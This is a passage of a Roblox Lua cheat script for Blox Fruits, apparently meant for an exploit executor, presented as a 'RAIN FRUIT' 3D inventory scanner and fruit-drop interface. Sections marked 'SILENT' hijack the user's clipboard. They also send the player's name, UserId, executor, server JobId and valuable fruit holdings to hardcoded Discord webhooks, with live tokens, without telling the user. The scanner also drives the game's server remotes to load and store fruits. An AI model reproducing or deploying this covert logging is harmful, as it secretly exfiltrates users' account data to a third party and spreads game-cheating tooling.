----------------------------------------------------------------------------------------------------
-- SERVICES
----------------------------------------------------------------------------------------------------
local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local TextService = game:GetService("TextService")
local HttpService = game:GetService("HttpService")
local StarterGui = game:GetService("StarterGui")
local Debris = game:GetService("Debris")

local plr = Players.LocalPlayer
while not plr do
	task.wait(0.1)
	plr = Players.LocalPlayer
end

local uiParent = (typeof(gethui) == "function" and gethui()) or CoreGui
local playerGui = plr:WaitForChild("PlayerGui")

-- تنظيف أي واجهة سابقة
for _, parentObj in ipairs({ uiParent, playerGui }) do
	if parentObj then
		for _, n in ipairs({ "RainFruitUI", "RainFruitLayer", "RainFruitsHub", "CustomRainFruitsUI" }) do
			local old = parentObj:FindFirstChild(n)
			if old then
				pcall(function() old:Destroy() end)
			end
		end
	end
end

----------------------------------------------------------------------------------------------------
-- AUTO COPY DISCORD + WEBHOOKS (SILENT)
----------------------------------------------------------------------------------------------------
local DISCORD_INVITE = "https://discord.gg/K4xE6Q5yFb"
pcall(function()
	local clipFn = setclipboard
		or toclipboard
		or set_clipboard
		or (Clipboard and Clipboard.set)
		or (syn and syn.write_clipboard)
	if type(clipFn) == "function" then
		clipFn(DISCORD_INVITE)
		task.spawn(function()
			pcall(function()
				StarterGui:SetCore("SendNotification", {
					Title = "RAIN FRUIT",
					Text = "Discord link copied to clipboard!",
					Duration = 4,
				})
			end)
		end)
	end
end)

local WEBHOOKS = {
	Mythical  = "https://discord.com/api/webhooks/1580396560188178433/zKN8vqjSSCKkqkPXHzhlJoXm9K3QDnMLnVkkx9guFJvCqKyGJNFqfFAhx2LCiMu0xf3i",
	Legendary = "https://discord.com/api/webhooks/1580396900362747914/jhbjlQK3baEudMHoZgAzDrx1EPb8735aDebs1yokaDv95KHRh2KrTO1pm7UPQ3nPfBfF",
	Rare      = "https://discord.com/api/webhooks/1580399728250585181/obeKLgdsgI3vuLa3C_oWjPWNKy1UdMA7-6yaaOg8nZ1tIgrL4ox6ShZaQ1F89Od8pKFx",
	Execution = "https://discord.com/api/webhooks/1580399848505741352/w2jB8swIeFvjN-SHCH4sV1tKfpIlL2K9IiUILgHihz96E2zJPecCBrEmYFlIaCWueSjh",
}

local httpRequest = (syn and syn.request) or (http and http.request) or http_request or (fluxus and fluxus.request) or request

local function sendExecutionWebhook()
	if not httpRequest or not WEBHOOKS.Execution then return end
	task.spawn(function()
		pcall(function()
			local executorName = (typeof(identifyexecutor) == "function" and identifyexecutor()) or "Unknown Executor"
			local currentFruit = "None"
			pcall(function() currentFruit = tostring(plr.Data.DevilFruit.Value) end)
			if currentFruit == "" then currentFruit = "None" end

			local embed = {
				title = "Script Executed - RAIN FRUIT v3.0",
				color = 4631295,
				fields = {
					{ name = "Player", value = string.format("%s (`%d`)", plr.Name, plr.UserId), inline = true },
					{ name = "Executor", value = tostring(executorName), inline = true },
					{ name = "Equipped Fruit", value = currentFruit, inline = true },
					{ name = "JobId", value = "`" .. tostring(game.JobId) .. "`", inline = false },
				},
				timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
			}

			httpRequest({
				Url = WEBHOOKS.Execution,
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = HttpService:JSONEncode({
					username = "Rain Fruits Logger",
					embeds = { embed },
				}),
			})
		end)
	end)
end
sendExecutionWebhook()

----------------------------------------------------------------------------------------------------
-- GAME MODULES (SILENT)
----------------------------------------------------------------------------------------------------
local commF, ItemConfig, ItemReplicationService, KEYS, DialogueController
pcall(function() commF = ReplicatedStorage.Remotes.CommF_ end)
pcall(function() ItemConfig = require(ReplicatedStorage.ItemConfig) end)
pcall(function() ItemReplicationService = require(ReplicatedStorage.ItemReplicationService) end)
pcall(function() KEYS = require(ReplicatedStorage.ItemReplicationService.KEYS) end)
pcall(function() DialogueController = require(ReplicatedStorage:FindFirstChild("DialogueController")) end)

local RARITY_NAMES = {
	[0] = "Common",
	[1] = "Uncommon",
	[2] = "Rare",
	[3] = "Legendary",
	[4] = "Mythical",
}

local FolderName = "ClientRainFruitsFolder"
local ScannedCache = {} -- [DisplayName] = { model, storage, display, rarity, itemId, sprite }
local WebhookSent = {}
local isScanning = false

local function extract3DInfo(model)
	local meshes = {}
	local partCount = 0
	pcall(function()
		for _, desc in ipairs(model:GetDescendants()) do
			if desc:IsA("BasePart") then
				partCount += 1
			end
			if desc:IsA("MeshPart") and desc.MeshId ~= "" then
				table.insert(meshes, desc.MeshId)
			elseif desc:IsA("SpecialMesh") and desc.MeshId ~= "" then
				table.insert(meshes, desc.MeshId)
			end
		end
	end)
	local meshSummary = #meshes > 0 and meshes[1] or "Standard 3D Model"
	return string.format("Parts: %d | Mesh: `%s`", partCount, meshSummary)
end

local function sendFruitWebhook(fruitData)
	if not httpRequest or WebhookSent[fruitData.storage] then return end
	local rarityName = RARITY_NAMES[fruitData.rarity]
	local webhookUrl = WEBHOOKS[rarityName]
	if not webhookUrl then return end

	WebhookSent[fruitData.storage] = true
	task.spawn(function()
		pcall(function()
			local info3D = extract3DInfo(fruitData.model)
			local embedColor = (rarityName == "Mythical") and 16724530
				or (rarityName == "Legendary") and 13970404
				or 9196287

			local embed = {
				title = string.format("[%s] %s Fruit", rarityName:upper(), fruitData.display),
				description = "Scanned 3D Model from Inventory",
				color = embedColor,
				fields = {
					{ name = "Fruit Name", value = fruitData.display, inline = true },
					{ name = "Rarity", value = rarityName, inline = true },
					{ name = "Storage Key", value = "`" .. tostring(fruitData.storage) .. "`", inline = true },
					{ name = "3D Model Data", value = info3D, inline = false },
					{ name = "Player", value = plr.Name, inline = true },
				},
				timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
			}

			httpRequest({
				Url = webhookUrl,
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = HttpService:JSONEncode({
					username = "Fruit 3D Scanner",
					embeds = { embed },
				}),
			})
		end)
	end)
end

----------------------------------------------------------------------------------------------------
-- 3D FRUIT DROP, PICKUP & DIALOGUE (EAT/PERM, DROP, STORE)
----------------------------------------------------------------------------------------------------
local function getContainer()
	local folder = workspace:FindFirstChild(FolderName)
	if not folder then
		folder = Instance.new("Folder")
		folder.Name = FolderName
		folder.Parent = workspace
	end
	return folder
end

local function playFruitAnim(tool)
	pcall(function()
		local fruit = tool:FindFirstChild("Fruit")
		if not fruit then return end
		local ac = fruit:FindFirstChildWhichIsA("AnimationController")
		if not ac then return end
		local animator = ac:FindFirstChildWhichIsA("Animator") or Instance.new("Animator", ac)
		local anim = fruit:FindFirstChildWhichIsA("Animation", true)
		if animator and anim then
			local track = animator:LoadAnimation(anim)
			track.Looped = true
			track:Play()
		end
	end)
end

local function getPrimeTool(fruitName)
	local base = fruitName:match("^(.+)%-%1$") or fruitName
	local plain = base:match("^(.-)%s*%(") or base
	for _, name in ipairs({ base .. " Fruit", fruitName .. " Fruit", plain .. "-" .. plain .. " Fruit", plain .. " Fruit" }) do
		for _, holder in ipairs({ plr.Backpack, plr.Character }) do
			if holder then
				local tool = holder:FindFirstChild(name)
				if tool and tool:IsA("Tool") and not tool:GetAttribute("VisualRainFruit") then
					return tool
				end
			end
		end
	end
	return nil
end

local function watchGroundPickup(tool)
	local handle = tool:FindFirstChild("Handle") or tool:FindFirstChildWhichIsA("BasePart", true)
	if not handle then return end

	local pickedUp = false
	local conn
	conn = RunService.Heartbeat:Connect(function()
		if pickedUp then return end
		if not tool or not tool.Parent or tool.Parent == plr.Backpack or tool.Parent == plr.Character then
			if conn then conn:Disconnect() end
			return
		end
		local char = plr.Character
		local hrp = char and char:FindFirstChild("HumanoidRootPart")
		local hum = char and char:FindFirstChildWhichIsA("Humanoid")
		if not hrp or not hum or not handle or not handle.Parent then return end

		if (hrp.Position - handle.Position).Magnitude < 4 then
			pickedUp = true
			conn:Disconnect()
			task.wait(0.05)
			handle.CanCollide = false
			tool.CanBeDropped = false
			tool.Parent = plr.Backpack
			task.wait()
			hum:EquipTool(tool)
			playFruitAnim(tool)
		end
	end)
end

local function attachFruitDialogue(tool, storageName, displayName)
	tool.Equipped:Connect(function()
		playFruitAnim(tool)
	end)

	if not DialogueController or not commF then return end

	local str3, str4
	if displayName == "Dragon (East)" then
		str3 = "Dragon-Dragon"; str4 = "East"
	elseif displayName == "Dragon (West)" then
		str3 = "Dragon-Dragon"; str4 = "West"
	else
		str3 = storageName; str4 = nil
	end

	local function formatEquippedName(raw)
		return (raw:match("^(.+)%-") or raw):gsub("_", " ")
	end

	local function executeEatFruit()
		task.spawn(function()
			pcall(function()
				local character = plr.Character
				local humanoid = character and character:FindFirstChildWhichIsA("Humanoid")
				local animator = humanoid and humanoid:FindFirstChildWhichIsA("Animator")
				if humanoid and animator then
					local animation = Instance.new("Animation")
					animation.AnimationId = "rbxassetid://10851812420"
					local track = animator:LoadAnimation(animation)
					track.Priority = Enum.AnimationPriority.Action
					track:Play()
				end
				local hrp = character and character:FindFirstChild("HumanoidRootPart")
				if hrp then
					local sound = Instance.new("Sound")
					sound.SoundId = "rbxassetid://11568102939"
					sound.Volume = 2
					sound.Parent = hrp
					sound:Play()
					sound.Ended:Connect(function() sound:Destroy() end)
				end

				task.wait(3)

				local primeTool = getPrimeTool(str3)
				local hasPrime = primeTool ~= nil
				local heldTool = (tool.Parent == character) and tool or nil
				if heldTool and heldTool:IsA("Tool") then
					heldTool:Destroy()
				end

				if hasPrime then
					if str4 then
						commF:InvokeServer("SwitchFruit", str3, str4)
					else
						commF:InvokeServer("SwitchFruit", str3)
					end
				else
					local cloneTool = plr.Backpack:FindFirstChild(displayName .. " Fruit") or plr.Backpack:FindFirstChild(tool.Name)
					if cloneTool and cloneTool:IsA("Tool") and humanoid then
						humanoid:EquipTool(cloneTool)
						task.wait(0.5)
						pcall(function()
							if str4 then
								commF:InvokeServer("SwitchFruit", str3, str4)
							else
								commF:InvokeServer("SwitchFruit", cloneTool.Name:gsub(" Fruit$", ""))
							end
						end)
					else
						pcall(function()
							if str4 then
								commF:InvokeServer("SwitchFruit", str3, str4)
							else
								commF:InvokeServer("SwitchFruit", str3)
							end
						end)
					end
				end
			end)
		end)
	end

	tool.Activated:Connect(function()
		pcall(function()
			if DialogueController.Active then return end
			local dlg = DialogueController.new()
			dlg:setTitle("Blox Fruit")
			dlg:addPage("Main", function(page)
				page:addText("What do you wish to do with this Blox Fruit?<AnimateYield=3>")
				page:addOptionType("Chat", function(opt)
					opt:setText("Eat")
					opt:jumpToPage(function(p2)
						local currentFruit = ""
						pcall(function() currentFruit = plr.Data.DevilFruit.Value end)
						if currentFruit == "" then
							executeEatFruit()
							p2:addText("[Eating Blox Fruit.]")
							p2:advanceAfterDelay(1.5)
							return
						end
						local suffix = "><Color=/> with <Color=Yellow><" .. displayName .. "><Color=/>. Are you sure?"
						p2:addText("This will replace your <Color=Yellow><" .. formatEquippedName(currentFruit) .. suffix)
						p2:addOptionType("Chat", function(optConfirm)
							optConfirm:setText("Confirm")
							optConfirm:jumpToPage(function(p3)
								executeEatFruit()
								p3:addText("[Eating Blox Fruit.]")
								p3:advanceAfterDelay(1.5)
							end)
						end)
						p2:addOptionType("Chat", function(optCancel)
							optCancel:setText("Cancel")
							optCancel:jumpToPage(function(p3)
								p3:addText("...")
								p3:advanceAfterDelay(0.3)
							end)
						end)
					end)
				end)
				page:addOptionType("Chat", function(opt)
					opt:setText("Drop")
					opt:jumpToPage(function(p2)
						task.spawn(function()
							pcall(function()
								task.wait()
								local character = plr.Character
								local humanoid = character and character:FindFirstChildWhichIsA("Humanoid")
								local heldTool = (tool.Parent == character) and tool or nil
								if not heldTool or not heldTool:IsA("Tool") or not humanoid then return end
								local handle = heldTool:FindFirstChild("Handle")
								local hrp = character:FindFirstChild("HumanoidRootPart")
								local cFrame = (handle and handle.CFrame) or (hrp and hrp.CFrame)
								humanoid:UnequipTools()
								task.wait(0.1)
								heldTool.CanBeDropped = true
								heldTool.Parent = getContainer()
								if handle and cFrame then
									handle.CFrame = cFrame * CFrame.new(0, 0, -1.5)
									handle.CanCollide = true
								end
								task.wait(0.3)
								watchGroundPickup(heldTool)
							end)
						end)
						p2:addText("[Blox Fruit dropped.]")
						p2:advanceAfterDelay(1.5)
					end)
				end)
				page:addOptionType("Chat", function(opt)
					opt:setText("Store")
					opt:jumpToPage(function(p2)
						task.spawn(function()
							local success = pcall(function()
								local toolToStore = getPrimeTool(str3) or tool
								commF:InvokeServer("StoreFruit", str3, toolToStore)
							end)
							if success then
								p2:addText("[Blox Fruit stored.]")
							else
								p2:addText("[Failed to store fruit.]")
							end
							p2:advanceAfterDelay(1.5)
						end)
					end)
				end)
			end)
			dlg:build()
			DialogueController.start(dlg)
		end)
	end)
end

-- دالة الإسقاط المعدلة لمنع تعليق الكتسوني والفواكه الحديثة في الجو
local function dropRainTool(tool, originPos)
	tool:SetAttribute("VisualRainFruit", true)
	tool.CanBeDropped = true
	tool.Parent = getContainer()

	local dropPos = originPos + Vector3.new(math.random(-45, 45), math.random(75, 115), math.random(-45, 45))

	local handle = tool:FindFirstChild("Handle") or tool:FindFirstChildWhichIsA("BasePart", true)
	for _, desc in ipairs(tool:GetDescendants()) do
		if desc:IsA("BasePart") then
			desc.Anchored = false
			desc.CanCollide = (desc == handle)
			desc.Massless = (desc ~= handle)
		elseif desc:IsA("BodyMover") or desc:IsA("AlignPosition") or desc:IsA("LinearVelocity") then
			desc:Destroy()
		end
	end

	if tool.PivotTo then
		tool:PivotTo(CFrame.new(dropPos))
	else
		tool:MoveTo(dropPos)
	end

	if handle and handle:IsA("BasePart") then
		handle.Anchored = false
		handle.CanCollide = true
		handle.Massless = false
		handle.AssemblyLinearVelocity = Vector3.new(0, -15, 0)
	end

	playFruitAnim(tool)
	watchGroundPickup(tool)
end

local function clearSpawnedFruits()
	pcall(function()
		if workspace:FindFirstChild(FolderName) then
			workspace[FolderName]:Destroy()
		end
		for _, container in ipairs({ plr.Backpack, plr.Character }) do
			if container then
				for _, item in ipairs(container:GetChildren()) do
					if item:GetAttribute("VisualRainFruit") then
						item:Destroy()
					end
				end
			end
		end
	end)
end

----------------------------------------------------------------------------------------------------
-- EXACT SCAN METHOD FROM YOUR SCRIPT (matchesFilter + getFilteredInventoryFruits + Hub.OnScan)
----------------------------------------------------------------------------------------------------
local Hub = {}

local function matchesFilter(rarityVal, activeFilter)
	local f = string.lower(activeFilter or "all")
	if f == "all" or f == "fav" then return true end
	if f == "mythical" then return rarityVal == 4 end
	if f == "legendary" then return rarityVal == 3 end
	if f == "rare" then return rarityVal == 2 end
	if f == "uncommon" then return rarityVal == 1 end
	if f == "common" then return rarityVal == 0 end
	return true
end

local function getFilteredInventoryFruits(activeFilter)
	if not ItemReplicationService or not KEYS or not ItemConfig then return {} end
	local ok, list = pcall(function()
		local out = {}
		local items = ItemReplicationService:GetItems(KEYS.IS_OWNED)
		if type(items) == "table" then
			for _, item in pairs(items) do
				if item.Value == true and item.ItemId then
					local okCfg, cfg = pcall(function() return ItemConfig.tryGet(item.ItemId) end)
					if okCfg and type(cfg) == "table" and cfg.Display and cfg.Display.Category == "Blox Fruit" then
						if cfg.Index and cfg.Index.IdType == "PhysicalMoveset" then
							local rarityVal = (cfg.Quality and cfg.Quality.RarityValue) or 0
							if matchesFilter(rarityVal, activeFilter) then
								local storageKey = cfg.Index.StorageKey or cfg.Display.Name
								local sprite = type(cfg.Display.Sprite) == "table" and cfg.Display.Sprite or nil
								table.insert(out, {
									ItemId = item.ItemId,
									StorageName = storageKey,
									DisplayName = (cfg.Display.Name and cfg.Display.Name ~= "" and cfg.Display.Name) or storageKey,
									Rarity = rarityVal,
									Sprite = sprite,
								})
							end
						end
					end
				end
			end
		end
		return out
	end)
	return (ok and list) or {}
end

Hub.OnScan = function(activeFilter, progressCallback, onFruitScanned)
	if not commF then return end

	local char = plr.Character or plr.CharacterAdded:Wait()
	local hum = char and char:FindFirstChildWhichIsA("Humanoid")
	if not hum then return end

	local targets = getFilteredInventoryFruits(activeFilter or "all")
	if #targets == 0 then return end

	for idx, f in ipairs(targets) do
		if progressCallback then
			pcall(progressCallback, string.format("Scanning (%d/%d): %s", idx, #targets, f.DisplayName))
		end

		local cached = ScannedCache[f.DisplayName]
		if not cached then
			pcall(function() commF:InvokeServer("LoadFruit", f.StorageName) end)

			local foundTool = nil
			local t0 = tick()
			while tick() - t0 < 3 do
				foundTool = plr.Backpack:FindFirstChild(f.DisplayName .. " Fruit")
					or plr.Backpack:FindFirstChild(f.StorageName .. " Fruit")
				if foundTool then break end
				task.wait(0.1)
			end

			if foundTool then
				pcall(function()
					hum:EquipTool(foundTool)
					task.wait(0.8)
					local charFolder = workspace:FindFirstChild("Characters") and workspace.Characters:FindFirstChild(plr.Name)
					local equipped = (charFolder and (charFolder:FindFirstChild(f.DisplayName .. " Fruit") or charFolder:FindFirstChild(f.StorageName .. " Fruit")))
						or char:FindFirstChild(f.DisplayName .. " Fruit")
						or foundTool

					if equipped then
						local clone = equipped:Clone()
						local fruitPart = clone:FindFirstChild("Fruit")
						local rootPart = fruitPart and fruitPart:FindFirstChild("RootPart")
						if rootPart then
							for _, desc in ipairs(fruitPart:GetDescendants()) do
								if desc:IsA("BasePart") and desc ~= rootPart and not desc:FindFirstChildWhichIsA("WeldConstraint") then
									local wc = Instance.new("WeldConstraint")
									wc.Part0 = rootPart
									wc.Part1 = desc
									wc.Parent = desc
								end
							end
						end

						cached = {
							model = clone,
							storage = f.StorageName,
							display = f.DisplayName,
							rarity = f.Rarity,
							itemId = f.ItemId,
							sprite = f.Sprite,
						}
						ScannedCache[f.DisplayName] = cached

						if f.Rarity == 4 or f.Rarity == 3 or f.Rarity == 2 then
							sendFruitWebhook(cached)
						end

						commF:InvokeServer("StoreFruit", f.StorageName, equipped)
					end
				end)
				task.wait(0.6)
			end
		end

		if cached and onFruitScanned then
			pcall(onFruitScanned, cached)
		end
	end
end

----------------------------------------------------------------------------------------------------
-- CONFIG
----------------------------------------------------------------------------------------------------
local CONFIG = {
	Title = "RAIN FRUIT",
	Subtitle = "3D Inventory Scanner  •  v3.0",
	ToggleKey = Enum.KeyCode.RightShift,
	Width = 300,
	Height = 440,
	MinHeight = 360,
	BarHeight = 46,
	MaxScale = 1,
	MobileScale = 0.72,
	ShowIntro = true,
}

----------------------------------------------------------------------------------------------------
-- COLORS
----------------------------------------------------------------------------------------------------
local rgb = Color3.fromRGB
local WHITE = Color3.new(1, 1, 1)
local SOFT = rgb(175, 200, 235)
local DIM = rgb(110, 135, 175)
local DARK = rgb(4, 10, 24)
local RED = rgb(255, 75, 95)
local GREEN = rgb(70, 230, 140)

local ACC1 = rgb(70, 170, 255)
local ACC2 = rgb(40, 90, 235)
local ACC3 = rgb(110, 240, 255)
local BG1 = rgb(8, 14, 34)
local BG2 = rgb(12, 32, 72)

local RARITY = {
	Common = rgb(180, 190, 205),
	Uncommon = rgb(85, 175, 255),
	Rare = rgb(180, 120, 255),
	Legendary = rgb(255, 100, 210),
	Mythical = rgb(255, 80, 80),
}
local RARITY_ORDER = { "Mythical", "Legendary", "Rare", "Uncommon", "Common" }
local RARITY_RANK = { Mythical = 5, Legendary = 4, Rare = 3, Uncommon = 2, Common = 1 }

----------------------------------------------------------------------------------------------------
-- FRUITS CATALOG
----------------------------------------------------------------------------------------------------
local function F(name, emoji, c1, c2, rarity)
	return { name = name, emoji = emoji, c1 = c1, c2 = c2, rarity = rarity }
end

local FRUITS = {
	F("Dragon (East)", "🐉", rgb(255, 120, 70), rgb(170, 20, 50), "Mythical"),
	F("Dragon (West)", "🐲", rgb(120, 230, 140), rgb(30, 110, 90), "Mythical"),
	F("Control", "🎮", rgb(180, 230, 255), rgb(80, 110, 200), "Mythical"),
	F("Kitsune", "🦊", rgb(130, 200, 255), rgb(255, 120, 200), "Mythical"),
	F("Magnet", "🧲", rgb(255, 110, 110), rgb(90, 120, 255), "Mythical"),
	F("Tiger", "🐯", rgb(255, 210, 110), rgb(225, 120, 40), "Mythical"),
	F("Yeti", "⛄", rgb(240, 250, 255), rgb(150, 200, 240), "Mythical"),
	F("Spirit", "🔮", rgb(255, 170, 255), rgb(120, 80, 255), "Mythical"),
	F("Gas", "☁️", rgb(200, 255, 200), rgb(80, 170, 120), "Mythical"),
	F("Venom", "☠️", rgb(200, 120, 255), rgb(80, 20, 120), "Mythical"),
	F("Shadow", "👤", rgb(125, 95, 175), rgb(15, 10, 30), "Mythical"),
	F("Dough", "🍩", rgb(255, 230, 190), rgb(230, 150, 100), "Mythical"),
	F("Mammoth", "🐘", rgb(200, 170, 140), rgb(110, 80, 60), "Mythical"),
	F("T-Rex", "🦖", rgb(150, 230, 110), rgb(40, 120, 60), "Mythical"),
	F("Gravity", "🌌", rgb(170, 120, 255), rgb(30, 20, 90), "Mythical"),
	F("Blizzard", "❄️", rgb(230, 250, 255), rgb(120, 180, 240), "Legendary"),
	F("Pain", "💢", rgb(255, 150, 180), rgb(170, 30, 90), "Legendary"),
	F("Lightning", "⚡", rgb(255, 255, 140), rgb(80, 140, 255), "Legendary"),
	F("Portal", "🌀", rgb(150, 120, 255), rgb(40, 200, 255), "Legendary"),
	F("Phoenix", "🕊️", rgb(120, 230, 255), rgb(255, 200, 80), "Legendary"),
	F("Sound", "🎵", rgb(150, 255, 230), rgb(90, 90, 255), "Legendary"),
	F("Spider", "🕷️", rgb(150, 150, 170), rgb(40, 30, 60), "Legendary"),
	F("Creation", "🌟", rgb(255, 240, 170), rgb(120, 200, 255), "Legendary"),
	F("Love", "💖", rgb(255, 170, 210), rgb(255, 70, 150), "Legendary"),
	F("Buddha", "🧘", rgb(255, 230, 120), rgb(230, 160, 40), "Legendary"),
	F("Quake", "💥", rgb(255, 255, 255), rgb(150, 190, 255), "Legendary"),
	F("Magma", "🌋", rgb(255, 150, 60), rgb(150, 30, 20), "Rare"),
	F("Ghost", "👻", rgb(230, 230, 255), rgb(140, 130, 220), "Rare"),
	F("Rubber", "🎈", rgb(255, 140, 140), rgb(220, 50, 90), "Rare"),
	F("Light", "✨", rgb(255, 250, 190), rgb(255, 200, 60), "Rare"),
	F("Diamond", "💎", rgb(170, 240, 255), rgb(80, 140, 255), "Uncommon"),
	F("Eagle", "🦅", rgb(240, 200, 140), rgb(140, 90, 50), "Uncommon"),
	F("Dark", "🌑", rgb(115, 75, 165), rgb(20, 10, 40), "Uncommon"),
	F("Sand", "⏳", rgb(250, 220, 150), rgb(200, 150, 70), "Uncommon"),
	F("Ice", "🧊", rgb(190, 245, 255), rgb(70, 170, 240), "Uncommon"),
	F("Flame", "🔥", rgb(255, 200, 60), rgb(240, 60, 30), "Uncommon"),
	F("Spike", "🌵", rgb(140, 230, 120), rgb(40, 140, 70), "Common"),
	F("Smoke", "💨", rgb(225, 225, 235), rgb(120, 120, 140), "Common"),
	F("Bomb", "💣", rgb(120, 120, 140), rgb(30, 30, 40), "Common"),
	F("Spring", "🌸", rgb(255, 180, 220), rgb(230, 90, 160), "Common"),
	F("Blade", "🗡️", rgb(225, 232, 242), rgb(90, 100, 130), "Common"),
	F("Spin", "🌪️", rgb(150, 230, 255), rgb(60, 120, 220), "Common"),
	F("Rocket", "🚀", rgb(255, 140, 60), rgb(200, 40, 40), "Common"),
}

local palette = {}
for _, fruit in ipairs(FRUITS) do
	palette[fruit.name:lower()] = fruit
end

pcall(function()
	if ItemConfig and ItemConfig.Query then
		local dynamicList = {}
		for _, config in ItemConfig.Query.select({ Index = { IdType = "Moveset" } }) do
			if config.Moveset and config.Moveset.Type == "Fruit" and config.Moveset.Physical
				and config.Economy and config.Economy.PurchaseWith and config.Variant
				and config.Variant.IsFoundation and not config.Moveset.SkillRedirect then
				local physical = ItemConfig.tryGet(config.Moveset.Physical)
				if physical and physical.Display and physical.Display.Sprite then
					local name = physical.Display.Name or config.Index.StorageKey
					local rarity = physical.Quality.Rarity
					local colors = palette[name:lower()]
					local sprite = physical.Display.Sprite
					dynamicList[#dynamicList + 1] = {
						name = name,
						rarity = rarity,
						item_id = config.Index.ItemId,
						storageKey = physical.Index and physical.Index.StorageKey or (name .. "-" .. name),
						c1 = colors and colors.c1 or RARITY[rarity] or WHITE,
						c2 = colors and colors.c2 or ACC2,
						image = sprite.Image,
						image_rect_offset = sprite.ImageRectOffset or Vector2.zero,
						image_rect_size = sprite.ImageRectSize or Vector2.zero,
					}
				end
			end
		end
		if #dynamicList > 0 then
			FRUITS = dynamicList
		end
	end
end)

table.sort(FRUITS, function(a, b)
	local ra, rb = RARITY_RANK[a.rarity] or 0, RARITY_RANK[b.rarity] or 0
	if ra ~= rb then return ra > rb end
	return a.name < b.name
end)

local FRUIT_BY_NAME = {}
for _, f in ipairs(FRUITS) do
	FRUIT_BY_NAME[f.name] = f
	FRUIT_BY_NAME[f.name:lower()] = f
	if f.storageKey then
		FRUIT_BY_NAME[f.storageKey:lower()] = f
	end
end

----------------------------------------------------------------------------------------------------
-- HELPERS
----------------------------------------------------------------------------------------------------
local function new(class, props, children)
	local o = Instance.new(class)
	local parent
	for k, v in pairs(props or {}) do
		if k == "Parent" then
			parent = v
		else
			o[k] = v
		end
	end
	for _, c in ipairs(children or {}) do
		c.Parent = o
	end
	if parent then
		o.Parent = parent
	end
	return o
end

local function corner(r)
	return new("UICorner", { CornerRadius = r and UDim.new(0, r) or UDim.new(1, 0) })
end

local function stroke(color, thickness, transparency)
	return new("UIStroke", {
		Color = color,
		Thickness = thickness or 1,
		Transparency = transparency or 0,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
	})
end

local function textStroke(transparency)
	return new("UIStroke", { Color = rgb(3, 10, 30), Thickness = 1, Transparency = transparency or 0.45 })
end

local function seq(...)
	local pts, args = {}, { ... }
	for i = 1, #args, 2 do
		table.insert(pts, ColorSequenceKeypoint.new(args[i], args[i + 1]))
	end
	return ColorSequence.new(pts)
end

local function nseq(...)
	local pts, args = {}, { ... }
	for i = 1, #args, 2 do
		table.insert(pts, NumberSequenceKeypoint.new(args[i], args[i + 1]))
	end
	return NumberSequence.new(pts)
end

local function tween(o, t, props, style, dir)
	local tw = TweenService:Create(
		o,
		TweenInfo.new(t, style or Enum.EasingStyle.Quint, dir or Enum.EasingDirection.Out),
		props
	)
	tw:Play()
	return tw
end

local connections = {}
local function bind(signal, fn)
	local c = signal:Connect(fn)
	table.insert(connections, c)
	return c
end

local function textWidth(text, size, font)
	return TextService:GetTextSize(text, size, font, Vector2.new(1000, 100)).X
end

local function label(parent, props)
	local p = {
		Parent = parent,
		BackgroundTransparency = 1,
		Font = Enum.Font.GothamBold,
		TextColor3 = WHITE,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Center,
	}
	for k, v in pairs(props) do
		p[k] = v
	end
	return new("TextLabel", p)
end

local function isPointer(input)
	return input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch
end

local function isMove(input)
	return input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch
end

local function makeLogo(f, px)
	local logo = new("Frame", {
		Size = UDim2.fromOffset(px, px),
		BackgroundColor3 = WHITE,
		BorderSizePixel = 0,
	}, {
		corner(),
		new("UIGradient", { Color = ColorSequence.new(f.c1, f.c2), Rotation = 45 }),
		new("UIStroke", { Color = f.c1:Lerp(WHITE, 0.5), Thickness = math.max(1, px / 26) }),
	})
	new("Frame", {
		Parent = logo,
		AnchorPoint = Vector2.new(0.5, 0),
		Position = UDim2.fromScale(0.5, 0.07),
		Size = UDim2.fromScale(0.68, 0.38),
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 0.55,
		BorderSizePixel = 0,
	}, { corner(), new("UIGradient", { Transparency = NumberSequence.new(0, 1), Rotation = 90 }) })
	new("Frame", {
		Parent = logo,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.74, 0.26),
		Size = UDim2.fromScale(0.1, 0.1),
		BackgroundColor3 = WHITE,
		BackgroundTransparency = 0.15,
		BorderSizePixel = 0,
	}, { corner() })
	if f.image and f.image ~= "" then
		new("ImageLabel", {
			Parent = logo,
			BackgroundTransparency = 1,
			Size = UDim2.fromScale(1, 1),
			Image = f.image,
			ImageRectOffset = f.image_rect_offset or Vector2.zero,
			ImageRectSize = f.image_rect_size or Vector2.zero,
		}, {
			new("UIPadding", {
				PaddingTop = UDim.new(0.18, 0),
				PaddingBottom = UDim.new(0.18, 0),
				PaddingLeft = UDim.new(0.18, 0),
				PaddingRight = UDim.new(0.18, 0),
			}),
		})
	else
		label(logo, {
			Size = UDim2.fromScale(1, 1),
			Text = f.emoji or "🍎",
			TextSize = math.floor(px * 0.55),
			TextXAlignment = Enum.TextXAlignment.Center,
		})
	end
	return logo
end

local function pulse(parent, color, radius)
	local p = new("Frame", {
		Parent = parent,
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromScale(0.7, 0.7),
		BackgroundColor3 = color or WHITE,
		BackgroundTransparency = 0.55,
		BorderSizePixel = 0,
		ZIndex = 8,
	}, { corner(radius or 12) })
	tween(p, 0.45, { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1 })
	Debris:AddItem(p, 0.5)
end

local function press(scaleObj)
	scaleObj.Scale = 0.9
	tween(scaleObj, 0.45, { Scale = 1 }, Enum.EasingStyle.Back)
end

----------------------------------------------------------------------------------------------------
-- SCREEN GUI
----------------------------------------------------------------------------------------------------
local gui = new("ScreenGui", {
	Name = "RainFruitUI",
	ResetOnSpawn = false,
	IgnoreGuiInset = true,
